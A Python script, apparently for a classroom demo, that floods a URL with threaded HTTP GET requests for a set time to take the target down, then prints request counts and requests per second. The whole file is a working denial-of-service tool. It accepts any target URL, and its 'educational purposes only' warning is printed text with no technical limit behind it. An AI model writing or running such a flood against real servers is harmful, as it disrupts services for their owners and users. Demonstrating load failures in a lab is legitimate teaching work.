import argparse
import requests
import threading
import time
import sys

# Global statistics
stats = {
    'successful_requests': 0,
    'failed_requests': 0
}

# Lock for updating global statistics
lock = threading.Lock()
stop_flag = False

def attack_worker(target_url):
    """
    Worker function simulating an attacker.
    Sends HTTP GET requests continuously until stop_flag is True.
    """
    success_count = 0
    fail_count = 0
    
    # We use explicit requests.get here to simulate new connections to overwhelm the server.
    while not stop_flag:
        try:
            # We add a short timeout to prevent threads from hanging forever if the server locks up
            response = requests.get(target_url, timeout=3)
            if response.status_code == 200:
                success_count += 1
            else:
                fail_count += 1
        except requests.exceptions.RequestException:
            # Reached here either due to connection refusal, timeout, or server crash
            fail_count += 1
            
    # Update global stats
    with lock:
        stats['successful_requests'] += success_count
        stats['failed_requests'] += fail_count

def main():
    global stop_flag
    parser = argparse.ArgumentParser(description="Simulation of Denial-of-Service (DoS) Attack")
    parser.add_argument('--target', type=str, required=True, help="Target URL (e.g., http://localhost:5000/api/account)")
    parser.add_argument('--threads', type=int, default=100, help="Number of concurrent threads (attackers)")
    parser.add_argument('--duration', type=int, default=30, help="Duration of the attack in seconds")
    
    args = parser.parse_args()
    
    print(f"[*] Target: {args.target}")
    print(f"[*] Threads: {args.threads}")
    print(f"[*] Attack Duration: {args.duration} seconds")
    
    print(f"\n[!] WARNING: This script is for educational purposes only.")
    print(f"[!] DO NOT use this against targets you do not own or have explicit permission to test.\n")
    print(f"[*] Starting attack simulation in 3 seconds...")
    time.sleep(3)
    
    start_time = time.time()
    
    threads = []
    
    # Create and start threads
    for i in range(args.threads):
        t = threading.Thread(target=attack_worker, args=(args.target,))
        threads.append(t)
        t.start()
        
    print("[*] All threads launched. Attack in progress...")
    print(f"[*] Open the React Dashboard NOW. Notice how it hangs.")
    print(f"[*] The attack will stop automatically in {args.duration} seconds...")
    
    # Wait for the specified duration
    time.sleep(args.duration)
    
    print("\n[*] Stopping all threads... Please wait.")
    stop_flag = True
    
    # Wait for all threads to complete
    for t in threads:
        t.join()
        
    end_time = time.time()
    total_time = end_time - start_time
    
    total_sent = stats['successful_requests'] + stats['failed_requests']
    req_per_sec = total_sent / total_time if total_time > 0 else 0
    
    print("\n" + "="*40)
    print("         ATTACK SIMULATION COMPLETE")
    print("="*40)
    print(f"Total Time Taken:     {total_time:.2f} seconds")
    print(f"Total Requests Sent:  {total_sent}")
    print(f"Successful Requests:  {stats['successful_requests']}")
    print(f"Failed/Timeouts:      {stats['failed_requests']}")
    print(f"Requests per Second:  {req_per_sec:.2f} rps")
    print("="*40)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[*] Attack interrupted by user. Exiting.")
        sys.exit(0)
